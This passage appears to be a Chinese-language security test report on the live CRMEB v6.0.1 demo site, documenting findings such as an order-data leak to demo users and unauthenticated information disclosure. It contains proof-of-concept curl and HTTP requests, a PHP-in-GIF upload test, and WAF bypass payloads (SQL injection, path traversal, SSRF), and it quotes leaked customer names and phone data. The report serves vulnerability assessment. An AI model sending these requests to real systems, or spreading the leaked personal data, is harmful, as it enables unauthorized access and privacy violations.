- 漏洞在 v6.0.1 中**不能通过 demo 账号直接利用**，但**若获得超级管理员权限仍可被利用**

---

#### 实测2: VULN-03 - 文件管理器

**测试请求**：
```bash
curl -X POST 'http://v6.crmeb.net/adminapi/system/file/login' \
  -H 'Authori-zation: Bearer <demo_token>' \
  -d '{"password":"crmeb"}'
```

**响应**：
```json
{"status":400,"msg":"暂无权限"}
```

**结论**：demo 用户无文件管理器访问权限。

---

#### 实测3: VULN-06 - 文件上传内容检测

**测试1 - 上传有效PNG图片**：
```bash
curl -X POST 'http://v6.crmeb.net/adminapi/image/scan_upload' \
  -F 'file=@real_png.png;type=image/png'
```
**响应**：
```json
{"status":200,"msg":"上传成功"}
```

**测试2 - 上传含PHP代码的GIF**：
```bash
# GIF89a头部 + <?php phpinfo(); ?>
curl -X POST 'http://v6.crmeb.net/adminapi/image/scan_upload' \
  -F 'file=@php_gif.gif;type=image/gif'
```
**响应**：
```json
{"status":400,"msg":"文件内容不合法"}
```

**结论**：v6.0.1 中 `checkFileContent()` **已被激活**，能有效检测图片中嵌入的 PHP 代码。该漏洞在 v6.0.1 中已修复。

---

#### 实测4: NEW-01 - 订单数据泄露（新发现）

**测试请求**：
```bash
curl 'http://v6.crmeb.net/adminapi/order/list' \
  -H 'Authori-zation: Bearer <demo_token>'
```

**泄露的数据字段**（实测返回 743 条订单记录）：
- `real_name`: 用户真实姓名（如 "吃的妈妈", "Yeric"）
- `user_phone`: 用户手机号（如 "17687761234"）
- `user_address`: 完整收货地址（如 "北京市 北京市 东城区 1997"）
- `pay_price`: 支付金额
- `pay_type`: 支付方式
- `nickname`, `phone`, `avatar`: 用户昵称、电话、头像

**POC**：
```http
GET /adminapi/order/list?page=1&limit=10 HTTP/1.1
Host: v6.crmeb.net
Authori-zation: Bearer <demo_token>
```

**结论**：demo 用户（level=1，非管理员）可以查看所有订单的完整客户隐私数据。这是一个**高危的数据泄露漏洞**。

---

#### 实测5: NEW-02 - 系统信息泄露

**无需认证的接口**：

| 接口 | 泄露信息 |
|------|----------|
| `GET /adminapi/login/info` | 系统版本、站点名称、Logo路径、验证码密钥(`key`) |
| `GET /adminapi/get_workerman_url` | WebSocket 地址 (ws://v6.crmeb.net/notice, ws://v6.crmeb.net/msg) |

**需认证的接口**：

| 接口 | 泄露信息 |
|------|----------|
| `GET /adminapi/system/info` | PHP版本、MySQL版本、Nginx版本、目录读写权限详情、服务运行状态 |

**POC（无需认证）**：
```http
GET /adminapi/login/info HTTP/1.1
Host: v6.crmeb.net
```

**响应**：
```json
{
  "status": 200,
  "data": {
    "site_name": "CRMEB标准版",
    "version": "CRMEB-BZ v6.0.1",
    "key": "6a062e28cf676",
    "login_captcha": 0
  }
}
```

**结论**：系统版本、验证码密钥等信息无需认证即可获取，为攻击者提供了信息收集便利。`login_captcha=0` 表明登录验证码已关闭，增大了暴力破解风险。

---

#### 实测6: VULN-05 - 升级系统

**升级页面**：`GET /adminapi/upgrade` → 返回完整的升级控制面板 HTML

**升级执行接口**：`GET /adminapi/upgrade/run?sleep=0&prefix=eb_&page=1`
- 返回 170 张数据库表的完整列表（表名、引擎、行数、注释等）
- 该接口在未认证时也可访问

**结论**：升级系统页面可访问，数据库结构信息可通过升级接口泄露。

---

#### 实测7: WAF 绕过测试

测试了多种 WAF 绕过技术：

| 绕过方式 | Payload | 结果 |
|----------|---------|------|
| 直接代码 | `echo 1;` | ❌ 被拦截 |
| URL编码 | `%65%63%68%6f%20%31%3b` | ❌ 被拦截 |
| 分块传输 | body分段 | ❌ 被拦截 |
| 纯数学表达式 | `1+1` | ✅ 绕过WAF |
| SQL注入 | `admin' OR 1=1-- -` | ❌ 被拦截 |
| 路径遍历 | `../../../etc/passwd` | ❌ 被拦截 |
| 内网SSRF | `http://127.0.0.1:6379/` | ❌ 被拦截 |

**结论**：WAF 防护较为全面，能拦截常见攻击向量。纯数据类 Payload 可绕过，但应用层权限检查阻止了实际利用。

---

### 实测总结

#### v5.6.4（源码审计）→ v6.0.1（在线环境）差异

| 变化 | 说明 |
|------|------|
| ✅ **已修复** | `checkFileContent()` 死代码问题 - v6.0.1中已激活 |
| ✅ **已加强** | WAF v9.7.0 拦截代码注入、SQL注入、路径遍历 |
| ⚠️ **仍存在** | eval() 代码执行 - 权限+WAF双重防护，但超管仍可利用 |
| ⚠️ **仍存在** | 升级系统远程代码执行风险 |
| 🔴 **新发现** | demo 用户可查看全部订单隐私数据（743条） |
| 🔴 **新发现** | 系统版本/配置信息无需认证即可获取 |

#### 综合风险评估

```
攻击难度: 中高（需要绕过WAF + 获取超级管理员权限）
最大风险: 供应链攻击（升级系统）+ 权限提升后eval代码执行
实际可利用: 订单数据泄露（当前demo账号即可触发）
```